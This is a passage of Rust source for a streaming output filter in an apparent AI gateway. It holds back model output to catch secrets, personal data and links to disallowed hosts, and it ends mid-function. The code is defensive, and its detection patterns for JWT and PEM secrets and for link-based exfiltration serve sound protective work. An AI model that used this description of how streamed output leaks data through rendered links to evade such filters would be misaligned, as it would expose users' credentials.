//! Streamed output hold-back window, cross-chunk link-exfiltration tracker and tool-call delta buffering (`INS-237..248`).
//!
//! Bytes already transmitted to a caller cannot be recalled (`INS-237`).
//! [`StreamFilter`] therefore:
//!
//! 1. Holds back a trailing window of streamed prose (default 512 bytes,
//!    UTF-8-boundary-aligned, `INS-238`) and scans it before releasing prefix
//!    bytes.
//! 2. Tracks Markdown inline links/images, Markdown reference-style link
//!    definitions (`[id]: url`) and HTML `href`/`src` attributes across chunk
//!    boundaries against a host allowlist (`INS-240`).
//! 3. Buffers streamed tool-call JSON deltas completely and releases only a
//!    whole call (`INS-241`).
//! 4. On a finding, withholds the held-back window and terminates with a
//!    policy notice on ordinary routes (`INS-242`, `INS-243`), or blocks,
//!    resets, marks partial output void and taints the tree on high-impact
//!    routes (`INS-244`, `INS-245`).
//! 5. Supports streaming-off mode (`streaming_enabled = false`), buffering the
//!    entire output before releasing a single byte (`INS-248`).

use std::borrow::Cow;
use std::collections::BTreeSet;

use serde::{Deserialize, Serialize};
use tatarus_core::TaintFlags;
use thiserror::Error;

use crate::fast_path::{detect_pii, detect_secrets};
use crate::normalize::{floor_char_boundary_index, normalize_url};

/// Default trailing hold-back window on streamed prose in bytes (`INS-238`).
pub const DEFAULT_HOLD_BACK_BYTES: usize = 512;

/// Default maximum buffered bytes for a single tool-call delta sequence.
pub const DEFAULT_MAX_TOOL_CALL_BYTES: usize = 1024 * 1024;

/// Default maximum buffered bytes when streaming is disabled on a route.
pub const DEFAULT_MAX_BUFFERED_RESPONSE_BYTES: usize = 4 * 1024 * 1024;

/// Standard policy notice appended when an ordinary streamed route is
/// terminated on a finding (`INS-242`).
pub const DEFAULT_POLICY_NOTICE: &str =
    "\n[Response terminated by Nexus TatarusGate content inspection policy]";

/// Maximum cross-chunk link-parser lookback bytes.
const LINK_TAIL_MAX_BYTES: usize = 2_048;

/// A streamed link scan reads the whole link tail again. Once the stream's
/// link credit is spent, a scan runs only when the bytes waiting for it are at
/// least this fraction of the tail (review finding 11). Each scan then costs at
/// most a constant multiple of the bytes it adds, and the total stays linear in
/// the input however the stream is framed. Bytes the link tracker has not
/// scanned are never released.
const LINK_RESCAN_DIVISOR: usize = 4;

/// Link-tracker work a streamed response may spend before it has earned any,
/// in bytes of link window scanned (review finding 11). While it lasts every
/// push is scanned for links, so a link completed by a small chunk is caught
/// by the push that completes it.
const LINK_SCAN_CREDIT_INITIAL_BYTES: usize = 1 << 20;

/// Link-tracker work each received byte earns, in bytes of link window
/// scanned. A stream framed as small deltas is then scanned for links every
/// few dozen bytes at worst, or once [`LINK_RESCAN_DIVISOR`] allows.
const LINK_SCAN_CREDIT_PER_INPUT_BYTE: usize = 64;

/// Work one link scan may spend per byte of its window, in bytes of candidate
/// values, decoded text and nested documents, before it fails closed (review
/// finding 11). Ordinary markup spends a small multiple of the window; only
/// many overlapping candidates that each run to the end of the window spend
/// more, and no renderer reads such text as one link.
const LINK_SCAN_WORK_PER_BYTE: usize = 32;

/// Work one link scan may spend whatever its window, on top of
/// [`LINK_SCAN_WORK_PER_BYTE`].
const LINK_SCAN_WORK_SLACK: usize = 32 * 1_024;

/// `srcdoc` documents nested deeper than this are a finding rather than
/// decoded again.
const MAX_SRCDOC_DEPTH: usize = 4;

/// Overlap bytes retained across incremental prose scans so multi-kilobyte
/// secrets (compact JWTs, PEM blocks) spanning chunk boundaries are always
/// caught (`TG-AUD-028`, `TG-AUD-030`, `AG-AUD-012`).
const SCAN_OVERLAP_BYTES: usize = 8_192;

/// Minimum newly buffered bytes before running an incremental batch scan when
/// `streaming_enabled == false`, guaranteeing strict O(N) CPU even on 4-byte
/// delta streams (`TG-AUD-030`).
const BUFFERED_SCAN_BATCH_BYTES: usize = 4_096;

/// Upper bound on dynamic hold-back extension when an unclosed high-confidence
/// secret prefix (`eyJ...` or `-----BEGIN ...`) is in flight (`TG-AUD-028`).
const MAX_DYNAMIC_SECRET_HOLDBACK_BYTES: usize = 16_384;

/// Detector work a streamed response may spend before it has earned any, in
/// bytes handed to the prose detectors (`CCA-003`). Every scan of a short
/// response fits inside it, so a secret completed by a one-byte chunk is still
/// caught by the push that completes it.
pub const STREAM_SCAN_CREDIT_INITIAL_BYTES: usize = 1 << 20;

/// Detector work each received byte earns, in bytes handed to the prose
/// detectors (`CCA-003`). A scan window is the hold-back, the new bytes and up
/// to 8 KiB (`SCAN_OVERLAP_BYTES`) of already released text, so a backend that frames
/// its output as one-byte deltas would otherwise buy about eight kilobytes of
/// scanning per byte; with the credit it buys at most this many, and the
/// filter scans less often instead of releasing anything unscanned.
pub const STREAM_SCAN_WORK_PER_INPUT_BYTE: usize = 64;

/// Unscanned bytes at which a streamed response is scanned whatever its credit
/// (`CCA-003`), so a very large chunk is never held unscanned until `finish`.
pub const STREAM_SCAN_BATCH_BYTES: usize = 4_096;

const _: () = assert!(STREAM_SCAN_WORK_PER_INPUT_BYTE > 1);
const _: () = assert!(STREAM_SCAN_BATCH_BYTES <= STREAM_SCAN_CREDIT_INITIAL_BYTES);

/// Kind of finding detected inside a stream.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum StreamFindingKind {
    /// Credential or private key detected in streamed output.
    Secret {
        /// Rule identifier (never the raw secret).
        detector_id: String,
    },
    /// Personal data detected in streamed output.
    PersonalData {
        /// Rule identifier (never the raw PII).
        detector_id: String,
    },
    /// Markdown, HTML, or CSS link pointing to a host outside the route's
    /// allowlist (`INS-240`).
    DisallowedLink {
        /// Lowercase host (or scheme) that failed the allowlist check; query
        /// string and path are omitted to avoid leaking exfiltrated data into
        /// logs.
        host_or_scheme: String,
    },
}

/// Configuration for [`StreamFilter`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct StreamFilterConfig {
    /// Trailing prose hold-back window in bytes (`INS-238`).
    pub hold_back_bytes: usize,
    /// Whether streaming is enabled on this route (`false` buffers the full
    /// response before releasing any byte per `INS-248`).
    pub streaming_enabled: bool,
    /// Whether this route is high-impact (selects `BlockAndReset` + void +
    /// taint vs `WithholdAndNotice` per `INS-242..245`).
    pub high_impact_route: bool,
    /// Whether cross-chunk Markdown/HTML/CSS link tracking is enabled (default
    /// `true` per `INS-240`).
    pub link_tracking: bool,
    /// Lowercase hostnames permitted in links when `link_tracking` is enabled.
    /// Empty means no external links are allowed.
    pub allowed_link_hosts: BTreeSet<String>,
    /// Maximum response buffer size when `streaming_enabled` is `false`.
    pub max_buffered_bytes: usize,
}

impl Default for StreamFilterConfig {
    fn default() -> Self {
        Self {
            hold_back_bytes: DEFAULT_HOLD_BACK_BYTES,
            streaming_enabled: true,
            high_impact_route: false,
            link_tracking: true,
            allowed_link_hosts: BTreeSet::new(),
            max_buffered_bytes: DEFAULT_MAX_BUFFERED_RESPONSE_BYTES,
        }
    }
}

/// Action returned by [`StreamFilter::push_chunk`] or [`StreamFilter::finish`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum StreamAction {
    /// Safe prefix bytes ready to flush to the caller (may be empty while the
    /// hold-back window fills).
    Emit(String),
    /// Ordinary-route finding: held-back bytes are withheld, stream ends with
    /// `notice` (`INS-242`, `INS-243`).
    WithholdAndNotice {
        /// Policy notice appended to close the stream.
        notice: &'static str,
        /// Finding recorded in telemetry/receipts.
        finding: StreamFindingKind,
        /// Taint delta raised by the finding.
        taint_delta: TaintFlags,
    },
    /// High-impact route finding: stream is reset, partial output is marked
    /// void and the delegation tree is tainted (`INS-244`, `INS-245`).
    BlockAndReset {
        /// Partial output of this turn MUST be treated as void by the caller.
        void_partial_output: bool,
        /// Finding recorded in telemetry/receipts.
        finding: StreamFindingKind,
        /// Taint delta raised by the finding.
        taint_delta: TaintFlags,
    },
    /// Route buffer ceiling exceeded when streaming is disabled.
    BufferLimitExceeded,
}

/// Tag name state (WHATWG HTML 13.2.5.8).
const TAG_NAME: u16 = 1 << 0;
/// Before attribute name state (13.2.5.32).
const BEFORE_ATTR_NAME: u16 = 1 << 1;
/// Attribute name state (13.2.5.33).
const ATTR_NAME: u16 = 1 << 2;
/// After attribute name state (13.2.5.34).
const AFTER_ATTR_NAME: u16 = 1 << 3;
/// Before attribute value state (13.2.5.35).
const BEFORE_ATTR_VALUE: u16 = 1 << 4;
/// Attribute value (double-quoted) state (13.2.5.36).
const VALUE_DOUBLE_QUOTED: u16 = 1 << 5;
/// Attribute value (single-quoted) state (13.2.5.37).
const VALUE_SINGLE_QUOTED: u16 = 1 << 6;
/// Attribute value (unquoted) state (13.2.5.38).
const VALUE_UNQUOTED: u16 = 1 << 7;
/// After attribute value (quoted) state (13.2.5.39).
const AFTER_QUOTED_VALUE: u16 = 1 << 8;
/// Self-closing start tag state (13.2.5.40).
const SELF_CLOSING: u16 = 1 << 9;
/// The states in which the tokenizer is inside a quoted attribute value.
const QUOTED_VALUE_STATES: u16 = VALUE_DOUBLE_QUOTED | VALUE_SINGLE_QUOTED;
/// Every tag state, in the order [`HtmlTagState::step`] visits them.
const TAG_STATES: [u16; 10] = [
    TAG_NAME,
    BEFORE_ATTR_NAME,
    ATTR_NAME,
    AFTER_ATTR_NAME,
    BEFORE_ATTR_VALUE,
    VALUE_DOUBLE_QUOTED,
    VALUE_SINGLE_QUOTED,
    VALUE_UNQUOTED,
    AFTER_QUOTED_VALUE,
    SELF_CLOSING,
];

/// HTML whitespace inside a tag: tab, line feed, form feed, carriage return
/// (which input preprocessing turns into a line feed) and space.
const fn is_html_whitespace_byte(byte: u8) -> bool {
    matches!(byte, b'\t' | b'\n' | 0x0C | b'\r' | b' ')
}

/// [`is_html_whitespace_byte`] for a `char`.
const fn is_html_whitespace(ch: char) -> bool {
    matches!(ch, '\t' | '\n' | '\u{000C}' | '\r' | ' ')
}

/// The states one tag state moves to on `byte`; `0` when `byte` ends the tag.
///
/// The transitions are those of the WHATWG HTML tokenizer (13.2.5.8 and
/// 13.2.5.32 to 13.2.5.40), with "reconsume" steps folded in. NUL is an
/// ordinary character in every state here, as it is there (it becomes U+FFFD
/// without changing state). Two deliberate additions (`EM-02d`) keep the
/// state set a superset of what a more lenient parser, and this filter's
/// earlier tokenizer, would be in, so that malformed markup errs toward an
/// attribute being present:
///
/// * `=` outside a quoted value may also be followed by an attribute value,
///   wherever it appears;
/// * a form feed before an attribute value may also have started an unquoted
///   value.
const fn tag_state_transition(state: u16, byte: u8) -> u16 {
    let whitespace = is_html_whitespace_byte(byte);
    match state {
        TAG_NAME => match byte {
            _ if whitespace => BEFORE_ATTR_NAME,
            b'/' => SELF_CLOSING,
            b'>' => 0,
            b'=' => TAG_NAME | BEFORE_ATTR_VALUE,
            _ => TAG_NAME,
        },
        BEFORE_ATTR_NAME => match byte {
            _ if whitespace => BEFORE_ATTR_NAME,
            b'/' => SELF_CLOSING,
            b'>' => 0,
            // `=` here starts an attribute name.
            b'=' => ATTR_NAME | BEFORE_ATTR_VALUE,
            _ => ATTR_NAME,
        },
        ATTR_NAME => match byte {
            _ if whitespace => AFTER_ATTR_NAME,
            b'/' => SELF_CLOSING,
            b'>' => 0,
            b'=' => BEFORE_ATTR_VALUE,
            _ => ATTR_NAME,
        },
        AFTER_ATTR_NAME => match byte {
            _ if whitespace => AFTER_ATTR_NAME,
            b'/' => SELF_CLOSING,
            b'>' => 0,
            b'=' => BEFORE_ATTR_VALUE,
            _ => ATTR_NAME,
        },
        BEFORE_ATTR_VALUE => match byte {
            0x0C => BEFORE_ATTR_VALUE | VALUE_UNQUOTED,
            _ if whitespace => BEFORE_ATTR_VALUE,
            b'"' => VALUE_DOUBLE_QUOTED,
            b'\'' => VALUE_SINGLE_QUOTED,
            b'>' => 0,
            // `=` here is the first character of an unquoted value.
            b'=' => VALUE_UNQUOTED | BEFORE_ATTR_VALUE,
            _ => VALUE_UNQUOTED,
        },
        VALUE_DOUBLE_QUOTED => match byte {
            b'"' => AFTER_QUOTED_VALUE,
            _ => VALUE_DOUBLE_QUOTED,
        },
        VALUE_SINGLE_QUOTED => match byte {
            b'\'' => AFTER_QUOTED_VALUE,
            _ => VALUE_SINGLE_QUOTED,
        },
        VALUE_UNQUOTED => match byte {
            _ if whitespace => BEFORE_ATTR_NAME,
            b'>' => 0,
            // Quotes, `<`, `=` and backticks are part of an unquoted value.
            b'=' => VALUE_UNQUOTED | BEFORE_ATTR_VALUE,
            _ => VALUE_UNQUOTED,
        },
        // After a quoted value or a solidus, anything else is reconsumed in the
        // before-attribute-name state.
        AFTER_QUOTED_VALUE | SELF_CLOSING => match byte {
            _ if whitespace => BEFORE_ATTR_NAME,
            b'/' => SELF_CLOSING,
            b'>' => 0,
            b'=' => ATTR_NAME | BEFORE_ATTR_VALUE,
            _ => ATTR_NAME,
        },
        _ => 0,
    }
}

/// HTML tag tokenizer state carried across chunk and buffer boundaries
/// (`CC-SWARM-008`, `EM-02d`).
///
/// The filter cannot know the context a renderer parses a `<` in (inside a
/// comment, a `textarea`, a quoted attribute of an earlier tag), so it does not
/// commit to one reading. Every `<` or `</` followed by an ASCII letter starts
/// a tag hypothesis, each hypothesis follows the WHATWG tokenizer states, and
/// `live` is the union of the states the hypotheses are in. A position can
/// start an attribute name if any hypothesis is outside a quoted value there.
///
/// This errs toward a URL on purpose. Markup quoted inside an attribute value,
/// as in `title="use <img src=https://other.example/a> here"`, is checked as a
/// tag although a browser loads nothing from it; that false positive is the
/// price of never missing a tag a more lenient parser would see (review
/// finding 12).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
struct HtmlTagState {
    /// Union of the tag states of all live hypotheses; `0` outside any tag.
    live: u16,
    /// The previous byte was `<` (tag open state).
    after_lt: bool,
    /// The previous two bytes were `</` (end tag open state).
    after_lt_slash: bool,
}

impl HtmlTagState {
    /// Whether some hypothesis is inside a tag.
    const fn in_tag(self) -> bool {
        self.live != 0
    }

    /// Whether some hypothesis is inside a tag and outside a quoted value.
    const fn outside_quoted_value(self) -> bool {
        self.live & !QUOTED_VALUE_STATES != 0
    }

    /// Whether `byte` is the first letter of a tag name.
    const fn starts_tag_name(self, byte: u8) -> bool {
        (self.after_lt || self.after_lt_slash) && byte.is_ascii_alphabetic()
    }

    fn step(&mut self, byte: u8) {
        let mut next = 0u16;
        if self.live != 0 {
            for state in TAG_STATES {
                if self.live & state != 0 {
                    next |= tag_state_transition(state, byte);
                }
            }
        }
        if self.starts_tag_name(byte) {
            next |= TAG_NAME;
        }
        self.after_lt_slash = self.after_lt && byte == b'/';
        self.after_lt = byte == b'<';
        self.live = next;
    }
}

fn advance_html_state(mut state: HtmlTagState, text: &str) -> HtmlTagState {
    for &byte in text.as_bytes() {
        state.step(byte);
    }
    state
}

/// Stateful filter for streamed model prose (`INS-237..248`).
///
/// No byte leaves the filter before it has been scanned together with the
/// hold-back window after it (`INS-238`). The work that scanning costs is
/// bounded per byte received (`CCA-003`): a stream starts with
/// [`STREAM_SCAN_CREDIT_INITIAL_BYTES`] of detector work and earns
/// [`STREAM_SCAN_WORK_PER_INPUT_BYTE`] for every byte it delivers; a push scans
/// when the credit covers the window, or once [`STREAM_SCAN_BATCH_BYTES`] wait
/// unscanned, and otherwise releases nothing new. A backend that frames its
/// output as tiny deltas therefore gets the same guarantee at a bounded cost,
/// never a cheaper scan.
#[derive(Debug)]
pub struct StreamFilter {
    config: StreamFilterConfig,
    pending: String,
    scanned_up_to: usize,
    link_scanned_up_to: usize,
    emitted_tail: String,
    link_tail: String,
    /// The prose hold-back the last scan established; bytes beyond it are
    /// released only once a later scan has covered them.
    hold_back_at_scan: usize,
    /// Offset in `pending` before which the last link scan found nothing that
    /// could still become a disallowed link. Nothing at or after it leaves.
    link_release_limit: usize,
    /// Detector work the stream may still spend before it earns more.
    scan_credit: usize,
    /// Link-tracker work the stream may still spend before it earns more.
    link_scan_credit: usize,
    /// Detector work the stream has spent so far, for telemetry and tests.
    scan_work_bytes: u64,
    link_tail_base_html_state: HtmlTagState,
    terminated: Option<StreamFindingKind>,
}

impl StreamFilter {
    /// Creates a new stream filter with `config`.
    #[must_use]
    pub fn new(config: StreamFilterConfig) -> Self {
        let hold_back_at_scan = config.hold_back_bytes;
        Self {
            config,
            pending: String::new(),
            scanned_up_to: 0,
            link_scanned_up_to: 0,
            emitted_tail: String::new(),
            link_tail: String::new(),
            hold_back_at_scan,
            link_release_limit: 0,
            scan_credit: STREAM_SCAN_CREDIT_INITIAL_BYTES,
            link_scan_credit: LINK_SCAN_CREDIT_INITIAL_BYTES,
            scan_work_bytes: 0,
            link_tail_base_html_state: HtmlTagState::default(),
            terminated: None,
        }
    }

    /// Bytes this stream has handed to the prose detectors so far (`CCA-003`).
    /// Bounded by [`STREAM_SCAN_CREDIT_INITIAL_BYTES`] plus
    /// [`STREAM_SCAN_WORK_PER_INPUT_BYTE`] per byte received, the batch
    /// backstop and the final scan in [`Self::finish`].
    #[must_use]
    pub const fn scan_work_bytes(&self) -> u64 {
        self.scan_work_bytes
    }

    /// Feeds the next streamed prose chunk into the filter.
    pub fn push_chunk(&mut self, chunk: &str) -> StreamAction {
        if let Some(ref existing) = self.terminated {
            return self.terminal_action(existing.clone());
        }

        if !self.config.streaming_enabled
            && self.pending.len().saturating_add(chunk.len()) > self.config.max_buffered_bytes
        {
            return StreamAction::BufferLimitExceeded;
        }

        self.pending.push_str(chunk);
        self.scan_credit = self
            .scan_credit
            .saturating_add(chunk.len().saturating_mul(STREAM_SCAN_WORK_PER_INPUT_BYTE))
            .min(STREAM_SCAN_CREDIT_INITIAL_BYTES);
        self.link_scan_credit = self
            .link_scan_credit
            .saturating_add(chunk.len().saturating_mul(LINK_SCAN_CREDIT_PER_INPUT_BYTE))
            .min(LINK_SCAN_CREDIT_INITIAL_BYTES);

        if !self.config.streaming_enabled {
            // In buffered mode no byte is emitted until `finish()`. Run incremental
            // link and DLP sweeps in amortized `BUFFERED_SCAN_BATCH_BYTES` batches
            // so 4 MiB of 4-byte chunks finishes in strict O(N) time (`TG-AUD-030`).
            let unscanned = self.pending.len().saturating_sub(self.scanned_up_to);
            if unscanned >= BUFFERED_SCAN_BATCH_BYTES
                && let Some(finding) = self.scan_pending(true)
            {
                self.pending.clear();
                self.terminated = Some(finding.clone());
                return self.terminal_action(finding);
            }
            return StreamAction::Emit(String::new());
        }

        // Scan when the stream's credit covers the window, or once enough waits
        // unscanned; otherwise release nothing new (`CCA-003`). What a scan
        // establishes, the hold-back included, stands until the next one.
        if self.streaming_scan_is_due() {
            if let Some(finding) = self.scan_pending(false) {
                self.pending.clear();
                self.terminated = Some(finding.clone());
                return self.terminal_action(finding);
            }
            self.hold_back_at_scan = self.prose_hold_back_bytes();
        }

        // Only bytes a scan has covered together with the hold-back after them
        // may leave (`INS-238`). Without a scan this push, nothing new may.
        // The link tracker keeps its own limit: it scans on its own cadence
        // (`LINK_RESCAN_DIVISOR`), and nothing it has not cleared leaves.
        let mut releasable = self.scanned_up_to.saturating_sub(self.hold_back_at_scan);
        if self.config.link_tracking {
            releasable = releasable.min(self.link_release_limit);
        }
        let split_at = floor_char_boundary_index(&self.pending, releasable);
        if split_at == 0 {
            return StreamAction::Emit(String::new());
        }
        let remainder = self.pending.split_off(split_at);
        let emitted = std::mem::replace(&mut self.pending, remainder);
        self.scanned_up_to = self.scanned_up_to.saturating_sub(split_at);
        self.link_scanned_up_to = self.link_scanned_up_to.saturating_sub(split_at);
        self.link_release_limit = self.link_release_limit.saturating_sub(split_at);
        self.emitted_tail.push_str(&emitted);
        trim_front_to_max(&mut self.emitted_tail, SCAN_OVERLAP_BYTES);
        StreamAction::Emit(emitted)
    }

    /// Completes the stream, scanning any remaining held-back bytes before
    /// releasing them.
    pub fn finish(&mut self) -> StreamAction {
        if let Some(ref existing) = self.terminated {
            return self.terminal_action(existing.clone());
        }
        if self.config.link_tracking {
            if self.link_scanned_up_to < self.pending.len() {
                let link_slice = self.pending.get(self.link_scanned_up_to..).unwrap_or("");
                if let Some(finding) = check_link_chunk(
                    &mut self.link_tail,
                    &mut self.link_tail_base_html_state,
                    link_slice,
                    &self.config.allowed_link_hosts,
                ) {
                    self.pending.clear();
                    self.terminated = Some(finding.clone());
                    return self.terminal_action(finding);
                }
                self.link_scanned_up_to = self.pending.len();
            }
            if let Some(finding) = link_finding(
                &self.link_tail,
                self.link_tail_base_html_state,
                &self.config.allowed_link_hosts,
                true,
            ) {
                self.pending.clear();
                self.terminated = Some(finding.clone());
                return self.terminal_action(finding);
            }
        }
        if let Some(finding) = self.scan_incremental_pending() {
            self.pending.clear();
            self.terminated = Some(finding.clone());
            return self.terminal_action(finding);
        }
        let final_bytes = std::mem::take(&mut self.pending);
        self.scanned_up_to = 0;
        self.link_scanned_up_to = 0;
        self.link_release_limit = 0;
        StreamAction::Emit(final_bytes)
    }

    /// Whether this push scans: when the credit covers the prose window, or
    /// once [`STREAM_SCAN_BATCH_BYTES`] wait unscanned (`CCA-003`). Credit grows
    /// [`STREAM_SCAN_WORK_PER_INPUT_BYTE`] times faster than the window, so a
    /// stream that is short of credit scans again within a few bytes.
    fn streaming_scan_is_due(&self) -> bool {
        let unscanned = self.pending.len().saturating_sub(self.scanned_up_to);
        if unscanned == 0 {
            return false;
        }
        unscanned >= STREAM_SCAN_BATCH_BYTES || self.scan_credit >= self.prose_window_len()
    }

    /// Runs the link tracker over the bytes it has not yet seen, when its
    /// cadence allows or `force_link` is set, then the prose detectors over the
    /// unscanned bytes and their overlap.
    fn scan_pending(&mut self, force_link: bool) -> Option<StreamFindingKind> {
        if self.config.link_tracking
            && (force_link || self.link_scan_is_due())
            && let Some(finding) = self.scan_links_pending()
        {
            return Some(finding);
        }
        self.scan_incremental_pending()
    }

    /// Whether the link tracker scans this push (finding 11): when its credit
    /// covers the link tail and the bytes waiting for it, or once those bytes
    /// are at least `1 / LINK_RESCAN_DIVISOR` of the tail. Each scan reads at
    /// most the tail plus the new bytes, so a stream framed as one-byte deltas
    /// costs a constant amount of link work per byte.
    fn link_scan_is_due(&self) -> bool {
        let unscanned = self.pending.len().saturating_sub(self.link_scanned_up_to);
        unscanned > 0
            && (self.link_scan_credit >= self.link_tail.len().saturating_add(unscanned)
                || unscanned.saturating_mul(LINK_RESCAN_DIVISOR) >= self.link_tail.len())
    }

    /// Scans the bytes the link tracker has not seen, then sets the offset up
    /// to which `pending` may be released as far as links are concerned.
    fn scan_links_pending(&mut self) -> Option<StreamFindingKind> {
        let unscanned = self.pending.len().saturating_sub(self.link_scanned_up_to);
        self.link_scan_credit = self
            .link_scan_credit
            .saturating_sub(self.link_tail.len().saturating_add(unscanned));
        if self.link_scanned_up_to < self.pending.len() {
            let link_slice = self.pending.get(self.link_scanned_up_to..).unwrap_or("");
            if let Some(finding) = check_link_chunk(
                &mut self.link_tail,
                &mut self.link_tail_base_html_state,
                link_slice,
                &self.config.allowed_link_hosts,
            ) {
                return Some(finding);
            }
            self.link_scanned_up_to = self.pending.len();
        }
        // The link tail now ends where `pending` ends.
        let hold = unclosed_link_hold_bytes(&self.link_tail, self.link_tail_base_html_state);
        self.link_release_limit = self.pending.len().saturating_sub(hold);
        None
    }

    /// Where the next prose scan starts in `pending`, and whether it prepends
    /// the released tail: it does when the overlap reaches back past the start
    /// of `pending`, so a secret that straddles a release is seen whole.
    fn prose_window_start(&self) -> (usize, bool) {
        let start = floor_char_boundary_index(
            &self.pending,
            self.scanned_up_to.saturating_sub(SCAN_OVERLAP_BYTES),
        );
        (start, start == 0 && !self.emitted_tail.is_empty())
    }

    /// Bytes the next prose scan would hand to the detectors.
    fn prose_window_len(&self) -> usize {
        let (start, with_tail) = self.prose_window_start();
        let tail = if with_tail {
            self.emitted_tail.len()
        } else {
            0
        };
        self.pending
            .len()
            .saturating_sub(start)
            .saturating_add(tail)
    }

    fn scan_incremental_pending(&mut self) -> Option<StreamFindingKind> {
        let (start, with_tail) = self.prose_window_start();
        let window = self.pending.get(start..).unwrap_or("");
        let (finding, scanned) = if with_tail {
            let mut combined =
                String::with_capacity(self.emitted_tail.len().saturating_add(window.len()));
            combined.push_str(&self.emitted_tail);
            combined.push_str(window);
            (scan_prose_for_findings(&combined), combined.len())
        } else {
            (scan_prose_for_findings(window), window.len())
        };
        self.scan_credit = self.scan_credit.saturating_sub(scanned);
        self.scan_work_bytes = self
            .scan_work_bytes
            .saturating_add(u64::try_from(scanned).unwrap_or(u64::MAX));
        self.scanned_up_to = self.pending.len();
        finding
    }

    /// Computes the prose hold-back requirement, dynamically extending up to
    /// `MAX_DYNAMIC_SECRET_HOLDBACK_BYTES` for in-flight compact JWT/PEM blocks
    /// (`TG-AUD-028`, `AG-AUD-012`). Unclosed link/URI markup whose destination
    /// host has not yet been validated is held by `link_release_limit`
    /// (`NTG-SWARM-013`).
    fn prose_hold_back_bytes(&self) -> usize {
        let mut hold = self.config.hold_back_bytes;
        if let Some(secret_start) = unclosed_secret_prefix_offset(&self.pending) {
            let needed = self.pending.len().saturating_sub(secret_start);
            hold = hold.max(needed.min(MAX_DYNAMIC_SECRET_HOLDBACK_BYTES));
        }
        hold
    }

    fn terminal_action(&self, finding: StreamFindingKind) -> StreamAction {
        let taint_delta = match &finding {
            StreamFindingKind::Secret { .. } | StreamFindingKind::PersonalData { .. } => {
                TaintFlags {
                    untrusted_content: self.config.high_impact_route,
                    sensitive_data: true,
                }
            }
            StreamFindingKind::DisallowedLink { .. } => TaintFlags {
                untrusted_content: true,
                sensitive_data: false,
            },
        };
        if self.config.high_impact_route {
            StreamAction::BlockAndReset {
                void_partial_output: true,
                finding,
                taint_delta,
            }
        } else {
            StreamAction::WithholdAndNotice {
                notice: DEFAULT_POLICY_NOTICE,
                finding,
                taint_delta,
            }
        }
    }
}

/// Returns the earliest byte offset inside the last
/// `MAX_DYNAMIC_SECRET_HOLDBACK_BYTES` of `pending` where an in-flight compact
/// JWT (`eyJ[A-Za-z0-9_.-]*` with `<= 2` dots reaching EOF) or incomplete PEM
/// private key (`-----BEGIN ...` without `PRIVATE KEY-----` yet) starts.
fn unclosed_secret_prefix_offset(pending: &str) -> Option<usize> {
    let tail_start = floor_char_boundary_index(
        pending,
        pending
            .len()
            .saturating_sub(MAX_DYNAMIC_SECRET_HOLDBACK_BYTES),
    );
    let tail = pending.get(tail_start..).unwrap_or("");
    let mut earliest: Option<usize> = None;

    // 1. In-flight compact JWT reaching the current end of `pending`.
    for (rel, _) in tail.match_indices("eyJ") {
        let abs = tail_start.saturating_add(rel);
        let left_ok = abs == 0
            || !pending
                .as_bytes()
                .get(abs.saturating_sub(1))
                .is_some_and(|b| b.is_ascii_alphanumeric() || matches!(*b, b'-' | b'_'));
        if !left_ok {
            continue;
        }
        let candidate = tail.get(rel..).unwrap_or("");
        let mut dots = 0usize;
        let all_jwt_chars = candidate.bytes().all(|b| {
            if b == b'.' {
                dots = dots.saturating_add(1);
                true
            } else {
                b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_')
            }
        });
        if all_jwt_chars && dots <= 2 {
            earliest = Some(earliest.map_or(abs, |prev| prev.min(abs)));
            break;
        }
    }

    // 2. Partial trailing `"e"` or `"ey"` right at EOF (important when configured
    //    `hold_back_bytes < 3`).
    for partial in ["ey", "e"] {
        if tail.ends_with(partial) {
            let abs = pending.len().saturating_sub(partial.len());
            let left_ok = abs == 0
                || !pending
                    .as_bytes()
                    .get(abs.saturating_sub(1))
                    .is_some_and(|b| b.is_ascii_alphanumeric() || matches!(*b, b'-' | b'_'));
            if left_ok {
                earliest = Some(earliest.map_or(abs, |prev| prev.min(abs)));
            }
        }
    }

    // 3. In-flight PEM private key header (`-----BEGIN ` before closing `-----`).
    if let Some(rel) = tail.rfind("-----BEGIN ") {
        let rest = tail.get(rel..).unwrap_or("");
        if rest.len() <= 96 && !rest.get(11..).unwrap_or("").contains("-----") {
            let abs = tail_start.saturating_add(rel);
            earliest = Some(earliest.map_or(abs, |prev| prev.min(abs)));
        }
    } else {
        const PEM_OPEN: &str = "-----BEGIN ";
        for prefix_len in (1..PEM_OPEN.len()).rev() {
            let pat = PEM_OPEN.get(..prefix_len).unwrap_or("");
            if !pat.is_empty() && tail.ends_with(pat) {
                let abs = pending.len().saturating_sub(prefix_len);
                earliest = Some(earliest.map_or(abs, |prev| prev.min(abs)));
                break;
            }
        }
    }

    earliest
}

/// Returns how many bytes at the end of `tail`, the link tracker's window,
/// must be held back: from the earliest unclosed link/URI opener, unclosed
/// destination whose scheme/authority is not yet finalized, open tag, or
/// partial CSS opener (`NTG-SWARM-013`). `tail` ends where the stream does, so
/// an opener already released still holds the destination that follows it.
/// The result is at most `LINK_TAIL_MAX_BYTES`.
fn unclosed_link_hold_bytes(tail: &str, base_html_state: HtmlTagState) -> usize {
    let mut scan = scan_links(tail, base_html_state, false);
    let mut earliest = scan.partial_css_opener;
    let mut hold_from = |offset: usize| {
        earliest = Some(earliest.map_or(offset, |prev: usize| prev.min(offset)));
    };

    for candidate in &scan.candidates {
        if candidate.syntax == LinkSyntax::Refused {
            hold_from(candidate.hold_start);
            continue;
        }
        if candidate.complete {
            continue;
        }
        if !scan.budget.charge(candidate.value.len()) {
            break;
        }
        let stable = stable_url_prefix(&candidate.value, candidate.syntax);
        let spellings = candidate_spellings(stable, candidate.syntax);
        let all_ready =
            !spellings.is_empty() && spellings.iter().all(|u| partial_ready_for_check(u));
        if !all_ready {
            hold_from(candidate.hold_start);
        }
    }
    if scan.budget.exhausted {
        // A window the tracker could not read in full is held whole.
        hold_from(0);
    }

    // Unclosed HTML open tag `<tag ...` (preserving quotes across `alt=">"`)
    // or trailing `<` / `<autolink...` at the end of `tail`.
    if let Some(start) = scan.html_index.trailing_unclosed_tag_start {
        hold_from(start);
    }

    // Trailing `]` that may become `](` or `]:` on the next chunk.
    if tail.ends_with(']') {
        hold_from(tail.len().saturating_sub(1));
